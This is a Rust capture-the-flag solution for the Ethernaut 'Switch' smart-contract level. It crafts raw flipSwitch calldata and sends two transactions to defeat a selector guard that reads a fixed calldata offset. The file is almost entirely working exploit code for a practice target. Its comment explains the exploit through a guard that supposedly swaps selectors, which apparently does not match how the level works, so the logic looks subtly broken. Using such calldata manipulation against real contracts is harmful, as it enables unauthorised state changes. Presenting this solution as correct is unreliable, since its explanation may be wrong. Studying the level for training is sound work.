//! Ethernaut 29 — Switch.
//!
//! Goal: Turn on `Switch`, leaving its `switchOn` flag true.
//!
//! https://github.com/ethernaut/blob/d05643a/contracts/src/levels/Switch.sol

use alloy::{
    primitives::{Bytes, FixedBytes, keccak256},
    providers::Provider,
    rpc::types::TransactionRequest,
};
use async_trait::async_trait;
use ctf::Actor;
use ctf::ethereum::ethernaut::lvl29_switch::*;

pub struct Exploit;

fn selector(signature: &str) -> [u8; 4] {
    keccak256(signature)[..4].try_into().expect("four bytes")
}

/// `flipSwitch(bytes)` calldata whose `_data` is `inner`.
fn flip_switch(inner: &[u8]) -> Bytes {
    let mut call = Vec::with_capacity(4 + 32 + 32 + inner.len());
    call.extend_from_slice(&selector("flipSwitch(bytes)"));
    call.extend_from_slice(
        &alloy::primitives::U256::from(32u8).to_be_bytes::<32>(),
    );
    call.extend_from_slice(
        &alloy::primitives::U256::from(inner.len()).to_be_bytes::<32>(),
    );
    call.extend_from_slice(inner);
    call.resize(call.len() + (32 - inner.len() % 32) % 32, 0);
    Bytes::from(call)
}

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let send = |input: Bytes| {
            provider.send_transaction(
                TransactionRequest::default()
                    .to(target.address)
                    .from(offender.address())
                    .input(input.into()),
            )
        };

        // The guard reads the selector at calldata offset 68, the first four
        // bytes of `_data`. Sending `turnSwitchOff ++ turnSwitchOn` passes
        // the guard, and the inner call lands on `turnSwitchOff`, which is
        // allowed only from the contract itself and swaps the guard to the
        // other selector.
        let off = Switch::new(target.address, provider.clone())
            .offSelector()
            .call()
            .await?;
        let on = selector("turnSwitchOn()");
        let mut first = off.to_vec();
        first.extend_from_slice(&on);
        send(flip_switch(&first)).await?.get_receipt().await?;

        // Now the guard wants the selector that turns the switch on.
        send(flip_switch(&on)).await?.get_receipt().await?;
        Ok(())
    }
}
